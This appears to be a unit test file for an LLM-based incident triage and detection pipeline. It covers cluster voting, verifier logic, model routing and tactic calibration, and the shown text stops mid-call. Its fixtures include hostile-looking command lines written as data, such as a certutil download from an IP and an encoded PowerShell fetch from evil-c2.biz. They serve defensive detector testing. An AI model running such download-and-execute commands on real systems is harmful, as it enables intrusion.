from __future__ import annotations

import json
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

from submission_agent.config import PipelineConfig, RuntimeEnv
from submission_agent.graph import EntityCluster, ScenarioEntityGraph
from submission_agent.harness import EvidenceBasket, HarnessRunner
from submission_agent.harness.agent_loop import InvestigationProposal
from submission_agent.llm.budget import BudgetTracker
from submission_agent.llm.client import CallOutcome, LLMResponse, OpenAICompatClient
from submission_agent.llm.cluster_prompts import (
    build_initial_vote_messages,
    build_investigator_initial_messages,
    build_ta_specialist_messages,
    build_verifier_messages,
)
from submission_agent.pipeline.base import ScenarioRunContext
from submission_agent.schema import CandidateHit, NormalizedEvent


def _make_graph(name: str = "secret-phish-ransomware-benign", n: int = 16) -> ScenarioEntityGraph:
    graph = ScenarioEntityGraph(name)
    graph.endpoint_hosts = {"wks-1", "srv-2"}
    for i in range(1, n + 1):
        pid = f"pr-{i:03d}"
        host = "wks-1" if i % 2 else "srv-2"
        ev = NormalizedEvent(
            pid,
            "f",
            i,
            "ecar",
            timestamp=1000.0 + i * 20.0,
            host=host,
            pid=str(100 + i),
            event_type="eCAR:PROCESS:CREATE",
            command_line=f"cmd-{i} " + ("x" * 60),
        )
        graph.events[pid] = ev
        c = EntityCluster(
            cluster_id=f"C{i:03d}",
            hosts=[host],
            start_ts=ev.timestamp,
            end_ts=ev.timestamp,
            score=10.0 - i * 0.1,
            event_ids=[pid],
            seed_ids=[pid],
            max_rule_score=0.0,
            modalities=["ecar"],
            card_summary=f"[C{i:03d}] host={host} | cmd-{i}",
        )
        graph.clusters.append(c)
        graph.cluster_by_id[c.cluster_id] = c
    return graph


def _make_ctx(
    budget: BudgetTracker,
    client: OpenAICompatClient,
    *,
    scenario_name: str = "secret-phish-ransomware-benign",
    models: list[str] | None = None,
    scenario_budget: float = 1.0,
) -> ScenarioRunContext:
    return ScenarioRunContext(
        scenario_name=scenario_name,
        index_path=Path("x"),
        data_dir=Path("y"),
        config=PipelineConfig.load(profile="default"),
        runtime_env=RuntimeEnv(
            "ans",
            "data",
            "http://localhost:9999/v1",
            "k",
            models or ["deepseek-v4.1-flash"],
        ),
        budget=budget,
        llm_client=client,
        scenario_budget_cny=scenario_budget,
        scenario_time_limit_seconds=360.0,
    )


class TestV9Phase1(unittest.TestCase):
    def test_prompts_anonymize_scenario_name_across_all_roles(self) -> None:
        secret_name = "holdout-06-pure-benign-kerberoast-apt28"
        graph = _make_graph(name=secret_name, n=5)
        basket = EvidenceBasket(graph)
        basket.register_visible_clusters(["C001"], is_initial=True)
        for msgs in (
            build_initial_vote_messages(
                graph=graph,
                basket=basket,
                initial_clusters=graph.clusters,
                is_compact=False,
                pid_to_clusters={},
            ),
            build_investigator_initial_messages(
                graph=graph,
                basket=basket,
                initial_clusters=graph.clusters,
                is_compact=False,
                pid_to_clusters={},
            ),
            build_verifier_messages(
                graph=graph,
                basket=basket,
                confirmed_clusters=[graph.clusters[0]],
                extra_pids=[],
                excluded_pids=set(),
                attack_summary="summary",
                pid_to_clusters={},
            ),
            build_ta_specialist_messages(
                graph=graph,
                basket=basket,
                confirmed_ids=["pr-001"],
                attack_summary="summary",
                draft_tactics=[],
                pid_to_clusters={},
            ),
        ):
            combined = "\n".join(m["content"] for m in msgs)
            self.assertNotIn(secret_name, combined)
            self.assertIn("isolated_enterprise_case", combined)

    def test_early_exit_blocks_dissenting_vote_insufficient_votes_and_rank15_signal(self) -> None:
        graph = _make_graph(n=16)
        budget = BudgetTracker(max_budget_cny=3.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget)
        ctx = _make_ctx(budget, client)
        runner = HarnessRunner(
            ctx=ctx,
            graph=graph,
            tier=1,
            ta_limit=3,
            max_physical_ids=260,
            max_clusters=16,
            max_events=120,
            min_time_for_llm=20.0,
            scenario_deadline=time.monotonic() + 300.0,
        )
        runner.basket.register_visible_clusters([c.cluster_id for c in graph.clusters], is_initial=True)

        lock = threading.Lock()
        idx = 0

        def _one_of_five_attack(**kwargs: object) -> CallOutcome:
            nonlocal idx
            del kwargs
            with lock:
                cur = idx
                idx += 1
            if cur == 0:
                d = {"verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.75}
            else:
                d = {"verdict": "benign", "confirmed_clusters": [], "confidence": 0.90}
            return CallOutcome(response=LLMResponse(json.dumps(d), "deepseek-v4.1-flash", "none", 100, 30, 0.001, d))

        with mock.patch.object(client, "chat_completion_outcome", side_effect=_one_of_five_attack):
            outcome = runner._run_initial_vote(initial_clusters=graph.clusters, is_compact=False)
        self.assertEqual(outcome.status, "benign_strong_check")
        self.assertIn("C001", outcome.lead_cluster_ids)

        idx = 0

        def _four_failed_one_benign(**kwargs: object) -> CallOutcome:
            nonlocal idx
            del kwargs
            with lock:
                cur = idx
                idx += 1
            if cur == 0:
                d = {"verdict": "benign", "confirmed_clusters": [], "confidence": 0.9}
                return CallOutcome(response=LLMResponse(json.dumps(d), "deepseek-v4.1-flash", "none", 100, 30, 0.001, d))
            return CallOutcome(response=None, error="timeout")

        with mock.patch.object(client, "chat_completion_outcome", side_effect=_four_failed_one_benign):
            outcome_low = runner._run_initial_vote(initial_clusters=graph.clusters, is_compact=False)
        self.assertEqual(outcome_low.status, "benign_strong_check")
        self.assertEqual(outcome_low.total_valid, 1)

        graph.clusters[14].max_rule_score = 0.86
        graph.clusters[14].modalities = ["ecar", "sysmon"]
        runner2 = HarnessRunner(
            ctx=ctx,
            graph=graph,
            tier=1,
            ta_limit=3,
            max_physical_ids=260,
            max_clusters=16,
            max_events=120,
            min_time_for_llm=20.0,
            scenario_deadline=time.monotonic() + 300.0,
        )

        def _all_benign(**kwargs: object) -> CallOutcome:
            msgs = kwargs.get("messages")
            sys_txt = str(msgs[0]["content"]) if isinstance(msgs, list) and msgs else ""
            if "first-pass incident triage" in sys_txt:
                d = {"verdict": "benign", "confirmed_clusters": [], "confidence": 0.9}
            else:
                d = {"action": "finalize", "verdict": "benign", "confidence": 0.9}
            return CallOutcome(response=LLMResponse(json.dumps(d), "deepseek-v4.1-flash", "low", 100, 30, 0.001, d))

        with mock.patch.object(client, "chat_completion_outcome", side_effect=_all_benign):
            pred, calls, _ = runner2.run()
        self.assertIsNotNone(pred)
        assert pred is not None
        self.assertEqual(pred.metadata.get("mode"), "harness_benign")
        self.assertGreater(calls, 5)

    def test_verifier_honors_majority_exclude_aliases_and_blocks_unconfirmed_companions(self) -> None:
        graph = _make_graph(n=3)
        graph.clusters[0].event_ids = ["pr-001", "pr-002"]
        graph.clusters[0].max_rule_score = 0.92
        graph.rule_hits_by_id["pr-001"] = [CandidateHit("pr-001", "u", "EXEC_PS_ENCODED", 0.92, ("TA0002",))]

        budget = BudgetTracker(max_budget_cny=3.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget)
        ctx = _make_ctx(budget, client)
        runner = HarnessRunner(
            ctx=ctx,
            graph=graph,
            tier=1,
            ta_limit=3,
            max_physical_ids=260,
            max_clusters=3,
            max_events=120,
            min_time_for_llm=20.0,
            scenario_deadline=time.monotonic() + 300.0,
        )
        runner.basket.register_visible_clusters(["C001", "C002"], is_initial=True)
        a1 = runner.basket.register_event("pr-001")
        a2 = runner.basket.register_event("pr-002")
        self.assertEqual((a1, a2), ("E1", "E2"))

        proposal = InvestigationProposal(
            verdict="attack",
            confirmed_clusters=[graph.clusters[0], graph.clusters[1]],
            extra_pids=[],
            excluded_pids=set(),
            attack_summary="test",
            confidence=0.9,
        )
        d_excl = {
            "action": "verdict",
            "verdict": "attack",
            "confirmed_clusters": ["C001"],
            "exclude_event_aliases": ["E2"],
            "confidence": 0.9,
        }
        ver_ok = CallOutcome(response=LLMResponse(json.dumps(d_excl), "deepseek-v4.1-flash", "low", 100, 30, 0.001, d_excl))
        with mock.patch.object(client, "chat_completion_outcome", return_value=ver_ok):
            kept, _, excl, _ = runner._run_verifier_vote(proposal, companion_cids={"C002"})
        self.assertEqual([c.cluster_id for c in kept], ["C001"])
        self.assertIn("pr-002", excl)

        ver_fail = CallOutcome(response=None, error="timeout")
        with mock.patch.object(client, "chat_completion_outcome", return_value=ver_fail):
            kept_fail, _, _, meta_fail = runner._run_verifier_vote(proposal, companion_cids={"C002"})
        self.assertEqual([c.cluster_id for c in kept_fail], ["C001"])
        self.assertEqual(meta_fail.get("verifier"), "failed_keep_primary")

        runner.rem_budget = 0.005
        kept_skip, _, _, meta_skip = runner._run_verifier_vote(proposal, companion_cids={"C002"})
        self.assertEqual([c.cluster_id for c in kept_skip], ["C001"])
        self.assertEqual(meta_skip.get("verifier"), "skipped_budget")

    def test_strong_model_reserves_full_max_tokens(self) -> None:
        budget = BudgetTracker(max_budget_cny=1.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget)
        out = client.chat_completion_outcome(
            model="glm-5.3",
            messages=[{"role": "user", "content": "x" * 300}],
            reasoning_effort="low",
            max_tokens=4608,
            scenario_budget_remaining_cny=0.08,
        )
        self.assertIsNone(out.response)
        self.assertEqual(out.error, "scenario_budget_exhausted")


class TestV9Phase2(unittest.TestCase):
    def test_21_scenario_baseline_preserves_shared_attack_and_suppresses_pervasive_bg(self) -> None:
        from collections import Counter

        from submission_agent.novelty.baseline import CrossScenarioBaseline

        b = CrossScenarioBaseline(
            num_online_scenarios=21,
            num_prior_scenarios=3,
            prior_df={"certified_bg": 2},
            prior_image_df={"known_sys_img": 1},
            online_df=Counter(
                {
                    "shared_attack_8": 8,
                    "burst_attack_3": 3,
                    "burst_bg_5": 5,
                    "pervasive_bg_16": 16,
                    "frequent_bg_12": 12,
                }
            ),
            online_image_df=Counter({"shared_implant_4": 4, "common_tool_15": 15}),
            online_total=Counter(
                {
                    "shared_attack_8": 12,
                    "burst_attack_3": 16,
                    "burst_bg_5": 22,
                    "pervasive_bg_16": 400,
                    "frequent_bg_12": 120,
                }
            ),
            per_scenario_counts={
                "s1": {
                    "shared_attack_8": 2,
                    "burst_attack_3": 12,
                    "burst_bg_5": 12,
                    "pervasive_bg_16": 25,
                    "frequent_bg_12": 10,
                    "certified_bg": 1,
                }
            },
            per_scenario_images={"s1": {"shared_implant_4", "common_tool_15", "known_sys_img"}},
        )
        self.assertFalse(b.should_suppress_rule("s1", "shared_attack_8"))
        self.assertFalse(b.should_suppress_rule("s1", "burst_attack_3"))
        self.assertGreater(b.novelty_score("s1", "shared_attack_8"), 0.0)
        self.assertGreater(b.novelty_score("s1", "burst_attack_3"), 0.0)
        self.assertEqual(b.novelty_score("s1", "burst_bg_5"), 0.0)
        self.assertTrue(b.is_novel_image("s1", "shared_implant_4"))

        self.assertTrue(b.should_suppress_rule("s1", "certified_bg"))
        self.assertTrue(b.should_suppress_rule("s1", "pervasive_bg_16"))
        self.assertEqual(b.novelty_score("s1", "pervasive_bg_16"), 0.0)
        self.assertEqual(b.novelty_score("s1", "frequent_bg_12"), 0.0)
        self.assertFalse(b.is_novel_image("s1", "known_sys_img"))
        self.assertFalse(b.is_novel_image("s1", "common_tool_15"))

    def test_heterogeneous_model_ensemble_routes_across_families(self) -> None:
        graph = _make_graph(n=6)
        graph.clusters[0].max_rule_score = 0.94
        graph.clusters[0].has_novel_image = True
        graph.rule_hits_by_id["pr-001"] = [CandidateHit("pr-001", "u", "EXEC_PS_ENCODED", 0.94, ("TA0002",))]

        budget = BudgetTracker(max_budget_cny=3.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget)
        ctx = _make_ctx(
            budget,
            client,
            models=["deepseek-v4.1-flash", "glm-5.3-flash", "glm-5.3", "hy4", "hy4-flash"],
            scenario_budget=1.2,
        )
        runner = HarnessRunner(
            ctx=ctx,
            graph=graph,
            tier=1,
            ta_limit=3,
            max_physical_ids=260,
            max_clusters=6,
            max_events=120,
            min_time_for_llm=20.0,
            scenario_deadline=time.monotonic() + 300.0,
        )
        models_by_stage: dict[str, list[str]] = {"vote": [], "ver": [], "ta": []}
        lock = threading.Lock()

        def _dispatch(**kwargs: object) -> CallOutcome:
            model = str(kwargs.get("model", ""))
            msgs = kwargs.get("messages")
            sys_txt = str(msgs[0]["content"]) if isinstance(msgs, list) and msgs else ""
            with lock:
                if "first-pass incident triage" in sys_txt:
                    models_by_stage["vote"].append(model)
                    d: dict[str, object] = {"verdict": "attack", "confirmed_clusters": ["C001", "C002"], "confidence": 0.9}
                elif "adversarial DFIR precision reviewer" in sys_txt:
                    models_by_stage["ver"].append(model)
                    d = {"action": "verdict", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.9}
                elif "tactic classification specialist" in sys_txt:
                    models_by_stage["ta"].append(model)
                    d = {"tactics": [{"ta": "TA0002", "confidence": 0.95, "evidence_aliases": ["E1"]}]}
                else:
                    d = {"action": "finalize", "verdict": "attack", "confirmed_clusters": ["C001", "C002"], "confidence": 0.9}
            return CallOutcome(response=LLMResponse(json.dumps(d), model, "low", 200, 40, 0.005, d))

        with mock.patch.object(client, "chat_completion_outcome", side_effect=_dispatch):
            pred, _, _ = runner.run()
        self.assertIsNotNone(pred)
        self.assertIn("deepseek-v4.1-flash", models_by_stage["vote"])
        self.assertIn("glm-5.3-flash", models_by_stage["vote"])
        self.assertEqual(set(models_by_stage["ver"]), {"deepseek-v4.1-flash", "glm-5.3"})
        self.assertEqual(models_by_stage["ver"].count("deepseek-v4.1-flash"), 2)
        self.assertEqual(set(models_by_stage["ta"]), {"deepseek-v4.1-flash", "glm-5.3", "glm-5.3-flash"})
        self.assertEqual(models_by_stage["ta"].count("deepseek-v4.1-flash"), 3)


class TestV9Phase3And4(unittest.TestCase):
    def test_winsec_4688_only_host_builds_process_tree_and_4689_lifecycle(self) -> None:
        import tempfile

        from submission_agent.novelty.baseline import CrossScenarioBaseline

        base_tmp = Path(".local-output")
        base_tmp.mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(dir=base_tmp) as tmp:
            root = Path(tmp)
            hdir = root / "data" / "SRV-XML-01.example.local"
            hdir.mkdir(parents=True)
            xml_lines = [
                '<Event><System><EventID>4688</EventID><TimeCreated SystemTime="2024-05-01T10:00:00Z"/><Computer>SRV-XML-01.example.local</Computer><Channel>Security</Channel></System><EventData><Data Name="SubjectUserName">alice</Data><Data Name="ProcessId">0x100</Data><Data Name="NewProcessId">0x200</Data><Data Name="NewProcessName">C:\\Windows\\System32\\cmd.exe</Data><Data Name="ParentProcessName">C:\\Windows\\explorer.exe</Data><Data Name="CommandLine">cmd.exe /c start</Data></EventData></Event>',
                '<Event><System><EventID>4688</EventID><TimeCreated SystemTime="2024-05-01T10:00:02Z"/><Computer>SRV-XML-01.example.local</Computer><Channel>Security</Channel></System><EventData><Data Name="SubjectUserName">alice</Data><Data Name="ProcessId">0x200</Data><Data Name="NewProcessId">0x300</Data><Data Name="NewProcessName">C:\\Windows\\System32\\certutil.exe</Data><Data Name="ParentProcessName">C:\\Windows\\System32\\cmd.exe</Data><Data Name="CommandLine">certutil.exe -urlcache -f http://203.0.113.9/a.exe a.exe</Data></EventData></Event>',
                '<Event><System><EventID>4689</EventID><TimeCreated SystemTime="2024-05-01T10:00:10Z"/><Computer>SRV-XML-01.example.local</Computer><Channel>Security</Channel></System><EventData><Data Name="SubjectUserName">alice</Data><Data Name="ProcessId">0x300</Data><Data Name="ProcessName">C:\\Windows\\System32\\certutil.exe</Data></EventData></Event>',
            ]
            (hdir / "windows_event_security.xml").write_text("\n".join(xml_lines) + "\n", encoding="utf-8")
            idx = {
                f"p{i}": {"filepath": "data/SRV-XML-01.example.local/windows_event_security.xml", "linenumber": i}
                for i in range(1, 4)
            }
            idx_path = root / "Label_Index.json"
            idx_path.write_text(json.dumps(idx), encoding="utf-8")
            graph = ScenarioEntityGraph.build(
                scenario_name="xml_only",
                index_path=idx_path,
                data_dir=root / "data",
                baseline=CrossScenarioBaseline(num_online_scenarios=1),
            )
            self.assertEqual(len(graph.procs), 2)
            self.assertTrue(any({"p1", "p2", "p3"}.issubset(set(c.event_ids)) for c in graph.clusters))

    def test_new_universal_rules_scanner_asrep_masquerade_smtp(self) -> None:
        from submission_agent.detectors.universal_rules import evaluate_universal_rules

        ev_nikto = NormalizedEvent(
            "r1", "f", 1, "web_access", host="web-1", event_type="web:GET", src_ip="203.0.113.5", url="/admin", extra={"user_agent": "Mozilla/5.00 (Nikto/2.1.6)"}
        )
        self.assertIn("RECON_WEB_SCANNER", [h.rule_id for h in evaluate_universal_rules(ev_nikto)])

        ev_asrep = NormalizedEvent(
            "r2", "f", 2, "win_security", host="dc-1", event_type="WinSec:4768", action="4768", user="svc_backup", extra={"PreAuthType": "0", "TicketEncryptionType": "0x17"}
        )
        self.assertIn("CRED_ASREP_ROAST_4768", [h.rule_id for h in evaluate_universal_rules(ev_asrep)])

        ev_masq = NormalizedEvent(
            "r3", "f", 3, "sysmon", host="wks-1", event_type="Sysmon:1", action="1", image_path="C:\\Users\\Public\\svchost.exe", extra={"OriginalFileName": "PowerShell.EXE"}
        )
        self.assertIn("EVASION_MASQUERADE_ORIG_FILENAME", [h.rule_id for h in evaluate_universal_rules(ev_masq)])

        ev_smtp = NormalizedEvent(
            "r4", "f", 4, "zeek_files", host="sensor", event_type="zeek:files", src_ip="203.0.113.99", target_path="invoice.hta", extra={"source": "smtp"}
        )
        self.assertIn("INIT_SUSPICIOUS_EXT_SMTP", [h.rule_id for h in evaluate_universal_rules(ev_smtp)])

    def test_host_cohesion_keeps_shared_rare_domain_and_slow_sparse_lateral(self) -> None:
        graph = ScenarioEntityGraph("cohesion_v9")
        graph.endpoint_hosts = {"web-01", "dc-01", "wks-02"}
        graph.host_to_ips = {"web-01": {"10.0.0.1"}, "dc-01": {"10.0.0.2"}, "wks-02": {"10.0.0.3"}}
        graph.ip_to_host = {"10.0.0.1": "web-01", "10.0.0.2": "dc-01", "10.0.0.3": "wks-02"}
        graph.ext_dom_total_hits["c2-stealth-beacon.biz"] = 3
        graph.events = {
            "e1": NormalizedEvent("e1", "f", 1, "sysmon", timestamp=1000.0, host="web-01", event_type="Sysmon:22", domain="c2-stealth-beacon.biz"),
            "e2": NormalizedEvent("e2", "f", 2, "sysmon", timestamp=1010.0, host="wks-02", event_type="Sysmon:22", domain="c2-stealth-beacon.biz"),
            "e3": NormalizedEvent("e3", "f", 3, "win_security", timestamp=1200.0, host="dc-01", event_type="WinSec:4624", src_ip="10.0.0.1"),
            "e4": NormalizedEvent("e4", "f", 4, "ecar", timestamp=5000.0, host="dc-01", event_type="eCAR:PROCESS:CREATE", command_line="whoami"),
        }
        graph.rule_hits_by_id["e1"] = [CandidateHit("e1", "u", "EXEC_WEBSHELL_CHILD", 0.93, ("TA0002",))]
        kept, pruned = graph.host_cohesion_filter(["e1", "e2", "e4"])
        self.assertEqual(pruned, set())
        self.assertEqual(sorted(kept), ["e1", "e2", "e4"])

    def test_search_indicator_matches_extra_and_decoded_ps_and_adds_facets(self) -> None:
        import base64

        from submission_agent.harness.forensic_tools import ForensicToolbox

        enc = base64.b64encode("Invoke-WebRequest http://evil-c2.biz/p.ps1".encode("utf-16-le")).decode()
        graph = ScenarioEntityGraph("tool_v9")
        graph.events["p1"] = NormalizedEvent(
            "p1", "f", 1, "ecar", timestamp=1000.0, host="wks-1", event_type="eCAR:PROCESS:CREATE", command_line=f"powershell.exe -enc {enc}"
        )
        graph.events["p2"] = NormalizedEvent(
            "p2", "f", 2, "win_security", timestamp=1010.0, host="srv-2", event_type="WinSec:4698", extra={"TaskContent": "http://evil-c2.biz/task.ps1"}
        )
        for i in range(3, 15):
            graph.events[f"p{i}"] = NormalizedEvent(
                f"p{i}", "f", i, "syslog", timestamp=1000.0 + i * 10.0, host="wks-1", event_type="syslog:app", summary="evil-c2.biz probe"
            )
        basket = EvidenceBasket(graph)
        tb = ForensicToolbox(graph, basket)
        txt, _, _ = tb.search_indicator(indicator="evil-c2.biz", max_results=5)
        self.assertIn("matched 14 events", txt)
        self.assertIn("hosts=", txt)
        self.assertIn("sources=", txt)
        txt_ps, _, _ = tb.search_indicator(indicator="Invoke-WebRequest", max_results=5)
        self.assertIn("matched 1 events", txt_ps)

    def test_phase4_ta_calibrator_prunes_secondary_rule_fp_and_cleans_ta0005(self) -> None:
        from submission_agent.pipeline.ta_calibrator import (
            aggregate_voted_tactics,
            build_semantic_ta_pool,
        )

        events = {
            "e1": NormalizedEvent("e1", "f", 1, "ecar", timestamp=100.0, host="lnx-1", event_type="eCAR:FILE:CREATE", target_path="/tmp/payload"),
            "e2": NormalizedEvent("e2", "f", 2, "ecar", timestamp=101.0, host="lnx-1", event_type="eCAR:PROCESS:CREATE", image_path="/tmp/payload", command_line="/tmp/payload"),
            "e3": NormalizedEvent("e3", "f", 3, "ecar", timestamp=102.0, host="lnx-1", event_type="eCAR:USER_SESSION:LOGIN", src_ip="10.0.0.5"),
        }
        rule_hits = {"e2": [CandidateHit("e2", "u", "EXEC_TEMP_SHM_BINARY", 0.88, ("TA0002", "TA0005"))]}
        pool = build_semantic_ta_pool(["e1", "e2", "e3"], events_by_id=events, rule_hits_by_id=rule_hits)
        self.assertNotIn("e1", pool.get("TA0005", []))
        self.assertNotIn("e3", pool.get("TA0008", []))

        alias_to_pid = {"E1": "e1", "E2": "e2", "E3": "e3"}
        samples = [
            [{"ta": "TA0002", "confidence": 0.95, "evidence_aliases": ["E2"]}, {"ta": "TA0005", "confidence": 0.8, "evidence_aliases": ["E2"]}],
            [{"ta": "TA0002", "confidence": 0.95, "evidence_aliases": ["E2"]}, {"ta": "TA0005", "confidence": 0.8, "evidence_aliases": ["E2"]}],
            [{"ta": "TA0002", "confidence": 0.95, "evidence_aliases": ["E2"]}],
            [{"ta": "TA0002", "confidence": 0.95, "evidence_aliases": ["E2"]}],
            [{"ta": "TA0002", "confidence": 0.95, "evidence_aliases": ["E2"]}],
        ]
        voted = aggregate_voted_tactics(
            samples,
            alias_to_pid=alias_to_pid,
            confirmed_ids=["e1", "e2", "e3"],
            events_by_id=events,
            rule_hits_by_id=rule_hits,
        )
        self.assertIn("TA0002", voted)
        self.assertNotIn("TA0005", voted)

    def test_phase4_ta_specialist_stratified_sampling_preserves_rare_modality(self) -> None:
        graph = _make_graph(n=1)
        graph.events.clear()
        pids: list[str] = []
        for i in range(1, 160):
            pid = f"ev-{i:03d}"
            graph.events[pid] = NormalizedEvent(
                pid, "f", i, "ecar", timestamp=1000.0 + i, host="wks-1", pid="10", event_type="eCAR:FILE:READ", target_path=f"C:\\f{i}.txt"
            )
            pids.append(pid)
        graph.events["ev-smtp"] = NormalizedEvent(
            "ev-smtp", "f", 200, "zeek_smtp", timestamp=1050.0, host="sensor-1", event_type="zeek:smtp", src_ip="203.0.113.52", summary="phish mail"
        )
        pids.append("ev-smtp")
        basket = EvidenceBasket(graph)
        msgs = build_ta_specialist_messages(
            graph=graph,
            basket=basket,
            confirmed_ids=pids,
            attack_summary="phish attack",
            draft_tactics=[],
            pid_to_clusters={},
            max_events=40,
        )
        self.assertIn("zeek:smtp", msgs[1]["content"])

    def test_benign_strong_check_escalates_and_disputes_dissenting_strong_signal(self) -> None:
        graph = _make_graph(n=4)
        graph.clusters[0].max_rule_score = 0.92
        graph.clusters[0].has_novel_image = True
        graph.rule_hits_by_id["pr-001"] = [CandidateHit("pr-001", "u", "C2_SELF_SIGNED_IP_CERT", 0.92, ("TA0011",))]

        budget = BudgetTracker(max_budget_cny=3.0, total_time_limit_seconds=600.0)
        client = OpenAICompatClient(base_url="http://localhost:9999/v1", api_key="k", budget=budget)
        ctx = _make_ctx(
            budget,
            client,
            models=["deepseek-v4.1-flash", "glm-5.3-flash", "glm-5.3", "hy4"],
            scenario_budget=1.2,
        )
        runner = HarnessRunner(
            ctx=ctx,
            graph=graph,
            tier=1,
            ta_limit=3,
            max_physical_ids=260,
            max_clusters=4,
            max_events=2,
            min_time_for_llm=20.0,
            scenario_deadline=time.monotonic() + 300.0,
        )
        vote_calls = 0
        loop1_calls: list[tuple[str, str]] = []
        blind_models: list[str] = []
        lock = threading.Lock()

        def _dispatch(**kwargs: object) -> CallOutcome:
            nonlocal vote_calls
            model = str(kwargs.get("model", ""))
            effort = str(kwargs.get("reasoning_effort", ""))
            msgs = kwargs.get("messages")
            sys_txt = str(msgs[0]["content"]) if isinstance(msgs, list) and msgs else ""
            with lock:
                if "first-pass incident triage" in sys_txt:
                    vote_calls += 1
                    if vote_calls == 1:
                        d: dict[str, object] = {"verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.85}
                    else:
                        d = {"verdict": "benign", "confirmed_clusters": [], "confidence": 0.85}
                elif "adversarial DFIR precision reviewer" in sys_txt:
                    blind_models.append(model)
                    d = {"action": "verdict", "verdict": "attack", "confirmed_clusters": ["C001"], "confidence": 0.9}
                elif "tactic classification specialist" in sys_txt:
                    d = {"tactics": [{"ta": "TA0011", "confidence": 0.95, "evidence_aliases": ["E1"]}]}
                else:
                    loop1_calls.append((model, effort))
                    if isinstance(msgs, list) and len(msgs) == 2:
                        d = {"action": "query", "calls": [{"tool": "inspect_cluster", "args": {"cluster_id": "C001"}}]}
                    else:
                        d = {"action": "finalize", "verdict": "benign", "confirmed_clusters": [], "confidence": 0.8}
            return CallOutcome(response=LLMResponse(json.dumps(d), model, effort or "low", 200, 40, 0.005, d))

        with mock.patch.object(client, "chat_completion_outcome", side_effect=_dispatch):
            pred, _, _ = runner.run()
        self.assertIsNotNone(pred)
        assert pred is not None
        self.assertIn(("deepseek-v4.1-flash", "high"), loop1_calls)
        self.assertIn("glm-5.3", blind_models)
        self.assertEqual(pred.physical_id_set, ["pr-001"])
        self.assertTrue(pred.metadata.get("loop1_benign_disputed"))

    def test_ta_calibrator_semantic_evidence_grounding_cluster_diversity_and_unanchored_gate(self) -> None:
        from submission_agent.pipeline.ta_calibrator import aggregate_voted_tactics

        events = {
            "p1": NormalizedEvent("p1", "f", 1, "ecar", timestamp=100.0, host="h1", pid="10", event_type="eCAR:PROCESS:CREATE", command_line="java -jar svc.jar"),
            "p2": NormalizedEvent("p2", "f", 2, "ecar", timestamp=101.0, host="h1", pid="10", event_type="eCAR:FLOW:CONNECT", dst_ip="198.51.100.5", dst_port="443"),
            "p3": NormalizedEvent("p3", "f", 3, "zeek_ssl", timestamp=101.0, host="sensor", uid="u1", event_type="zeek:ssl", dst_ip="198.51.100.5", dst_port="443"),
            "p4": NormalizedEvent("p4", "f", 4, "ecar", timestamp=110.0, host="h1", pid="20", event_type="eCAR:PROCESS:CREATE", command_line="/usr/local/bin/tool"),
            "p5": NormalizedEvent("p5", "f", 5, "ecar", timestamp=120.0, host="h1", pid="21", event_type="eCAR:PROCESS:CREATE", command_line="/usr/local/bin/dump"),
        }
        rule_hits = {"p3": [CandidateHit("p3", "u", "C2_SELF_SIGNED_IP_CERT", 0.90, ("TA0011",))]}
        alias_to_pid = {f"E{i}": f"p{i}" for i in range(1, 6)}
        pid_to_cluster = {"p1": "C001", "p2": "C001", "p3": "C001", "p4": "C002", "p5": "C002"}
        sample_dispersed_ta3_a = [
            {"ta": "TA0011", "confidence": 0.95, "evidence_aliases": ["E3", "E2"]},
            {"ta": "TA0002", "confidence": 0.90, "evidence_aliases": ["E1", "E2", "E3"]},
            {"ta": "TA0003", "confidence": 0.80, "evidence_aliases": ["E4"]},
        ]
        sample_dispersed_ta3_b = [
            {"ta": "TA0011", "confidence": 0.95, "evidence_aliases": ["E3", "E2"]},
            {"ta": "TA0002", "confidence": 0.90, "evidence_aliases": ["E1", "E2", "E3"]},
            {"ta": "TA0003", "confidence": 0.80, "evidence_aliases": ["E5"]},
        ]
        sample_dispersed_ta3_c = [
            {"ta": "TA0011", "confidence": 0.95, "evidence_aliases": ["E3", "E2"]},
            {"ta": "TA0002", "confidence": 0.90, "evidence_aliases": ["E1", "E2", "E3"]},
            {"ta": "TA0003", "confidence": 0.80, "evidence_aliases": ["E1"]},
        ]
        sample_clean = [
            {"ta": "TA0011", "confidence": 0.95, "evidence_aliases": ["E3", "E2"]},
            {"ta": "TA0002", "confidence": 0.90, "evidence_aliases": ["E1", "E2", "E3"]},
        ]
        voted = aggregate_voted_tactics(
            [sample_dispersed_ta3_a, sample_dispersed_ta3_b, sample_dispersed_ta3_c, sample_clean, sample_clean],
            alias_to_pid=alias_to_pid,
            confirmed_ids=["p1", "p2", "p3", "p4", "p5"],
            events_by_id=events,
            rule_hits_by_id=rule_hits,
            pid_to_cluster=pid_to_cluster,
        )
        self.assertIn("TA0011", voted)
        self.assertIn("TA0002", voted)
        self.assertNotIn("TA0003", voted)
        self.assertEqual(voted["TA0002"][0], "p1")
        self.assertEqual(set(voted["TA0002"]), {"p1", "p2", "p3"})

        sample_focused_ta3 = [
            {"ta": "TA0011", "confidence": 0.95, "evidence_aliases": ["E3", "E2"]},
            {"ta": "TA0002", "confidence": 0.90, "evidence_aliases": ["E1", "E2", "E3"]},
            {"ta": "TA0003", "confidence": 0.86, "evidence_aliases": ["E4"]},
        ]
        voted_focused = aggregate_voted_tactics(
            [sample_focused_ta3, sample_focused_ta3, sample_focused_ta3, sample_clean, sample_clean],
            alias_to_pid=alias_to_pid,
            confirmed_ids=["p1", "p2", "p3", "p4", "p5"],
            events_by_id=events,
            rule_hits_by_id=rule_hits,
            pid_to_cluster=pid_to_cluster,
        )
        self.assertIn("TA0003", voted_focused)

        graph = _make_graph(n=1)
        graph.events = {"p1": events["p1"]}
        graph.rule_hits_by_id = {"p1": [CandidateHit("p1", "u", "EXEC_TEMP_SHM_BINARY", 0.88, ("TA0002", "TA0005"))]}
        basket = EvidenceBasket(graph)
        msgs = build_ta_specialist_messages(
            graph=graph,
